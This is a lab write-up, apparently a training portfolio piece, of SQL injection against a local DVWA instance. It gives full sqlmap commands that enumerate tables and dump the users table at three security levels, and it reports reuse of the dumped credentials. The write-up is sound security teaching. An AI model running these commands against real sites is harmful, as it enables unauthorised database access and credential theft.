# SQL Injection — DVWA + SQLMap

A hands-on walkthrough of SQL injection using **DVWA (Damn Vulnerable Web Application)** and **SQLMap**, covering manual injection and automated exploitation across Low, Medium, and High security levels.

---

## Tools & Environment

| Tool | Purpose |
|------|---------|
| DVWA | Intentionally vulnerable web app target |
| SQLMap | Automated SQL injection tool |
| Apache + MySQL | Local web server stack for DVWA |
| Browser DevTools | Cookie extraction for authenticated requests |

---

## Setup — DVWA Installation

Started the Apache and MySQL services, which are required for DVWA to run. Used `sudo mysql -u root` to access the MySQL database as root, then created a new database called `dvwa` with a dedicated user and granted it full access so DVWA can connect properly.

![screenshot-01](screenshots/screenshot-01.png)

Next, opened the DVWA configuration file and edited the database connection details — username, password, and database name — so DVWA can connect to the local MySQL instance.

![screenshot-02](screenshots/screenshot-02.png)

![screenshot-03](screenshots/screenshot-03.png)

After completing the configuration, opened DVWA in the browser and clicked **Create / Reset Database** to initialize it successfully.

![screenshot-04](screenshots/screenshot-04.png)

---

## Part A — Security Level: Low

Logged into DVWA as `admin` and set the security level to **Low** via the DVWA Security settings. Then navigated to the SQL Injection module and entered `1` in the User ID field — this confirms the parameter is injectable and returns user information such as the admin profile.

![screenshot-05](screenshots/screenshot-05.png)

![screenshot-06](screenshots/screenshot-06.png)

![screenshot-07](screenshots/screenshot-07.png)

To run SQLMap with an authenticated session, opened Browser DevTools → Network tab → Cookies and captured the `PHPSESSID` session cookie.

![screenshot-08](screenshots/screenshot-08.png)

**Detect injection point:**
```bash
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<session>; security=low"
```

![screenshot-09](screenshots/screenshot-09.png)

![screenshot-10](screenshots/screenshot-10.png)

![screenshot-11](screenshots/screenshot-11.png)

**Enumerate database tables:**
```bash
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<session>; security=low" --tables
```

![screenshot-12](screenshots/screenshot-12.png)

![screenshot-13](screenshots/screenshot-13.png)

**Enumerate columns in the `users` table:**
```bash
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<session>; security=low" -T users --columns
```

![screenshot-14](screenshots/screenshot-14.png)

![screenshot-15](screenshots/screenshot-15.png)

**Dump all credentials:**
```bash
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<session>; security=low" -T users --dump
```

![screenshot-16](screenshots/screenshot-16.png)

![screenshot-17](screenshots/screenshot-17.png)

![screenshot-18](screenshots/screenshot-18.png)

Used the extracted credentials — username `1337` with password `charley` — to log into DVWA.

![screenshot-19](screenshots/screenshot-19.png)

Login was successful, confirming full credential extraction at Low security level.

![screenshot-20](screenshots/screenshot-20.png)

![screenshot-21](screenshots/screenshot-21.png)

---

## Part B — Security Level: Medium

Changed the security level to **Medium**. DVWA at this level applies basic server-side filtering. Ran the same SQLMap workflow with `security=medium`.

**Detect injection point:**
```bash
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<session>; security=medium"
```

![screenshot-22](screenshots/screenshot-22.png)

![screenshot-23](screenshots/screenshot-23.png)

![screenshot-24](screenshots/screenshot-24.png)

![screenshot-25](screenshots/screenshot-25.png)

**Enumerate tables:**
```bash
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<session>; security=medium" --tables
```

![screenshot-26](screenshots/screenshot-26.png)

![screenshot-27](screenshots/screenshot-27.png)

**Enumerate columns:**
```bash
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<session>; security=medium" -T users --columns
```

![screenshot-28](screenshots/screenshot-28.png)

![screenshot-29](screenshots/screenshot-29.png)

**Dump credentials** — demonstrates that SQLMap can bypass basic input filtering and extract usernames and passwords even at Medium security:
```bash
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<session>; security=medium" -T users --dump
```

![screenshot-30](screenshots/screenshot-30.png)

![screenshot-31](screenshots/screenshot-31.png)

Used the extracted credentials — username `smithy` with password `password` — to log in.

![screenshot-32](screenshots/screenshot-32.png)

Login was successful, confirming that basic server-side filtering alone is not sufficient protection.

![screenshot-33](screenshots/screenshot-33.png)

![screenshot-34](screenshots/screenshot-34.png)

---

## Part C — Security Level: High

Changed the security level to **High**. DVWA at this level uses stricter controls and randomized tokens. Ran the same enumeration workflow with `security=high`.

Login confirmed successful after credential extraction.

![screenshot-35](screenshots/screenshot-35.png)

**Enumerate tables:**
```bash
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<session>; security=high" --tables
```

![screenshot-36](screenshots/screenshot-36.png)

![screenshot-37](screenshots/screenshot-37.png)

**Enumerate columns:**
```bash
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<session>; security=high" -T users --columns
```

![screenshot-38](screenshots/screenshot-38.png)

![screenshot-39](screenshots/screenshot-39.png)

![screenshot-40](screenshots/screenshot-40.png)

![screenshot-41](screenshots/screenshot-41.png)

![screenshot-42](screenshots/screenshot-42.png)

![screenshot-43](screenshots/screenshot-43.png)

![screenshot-44](screenshots/screenshot-44.png)

---

## Key Takeaways

- SQL injection remains one of the most critical web vulnerabilities (OWASP Top 10 A03)
- Automated tools like SQLMap can bypass input filtering at multiple security levels
- The only reliable defense is **parameterized queries / prepared statements** — not input sanitization alone
- Session cookies are high-value targets; capturing them enables fully authenticated attacks

---

## Disclaimer

This lab was performed in a controlled, local environment using DVWA, which is purpose-built for security training. Do not use these techniques on systems you do not own or have explicit permission to test.
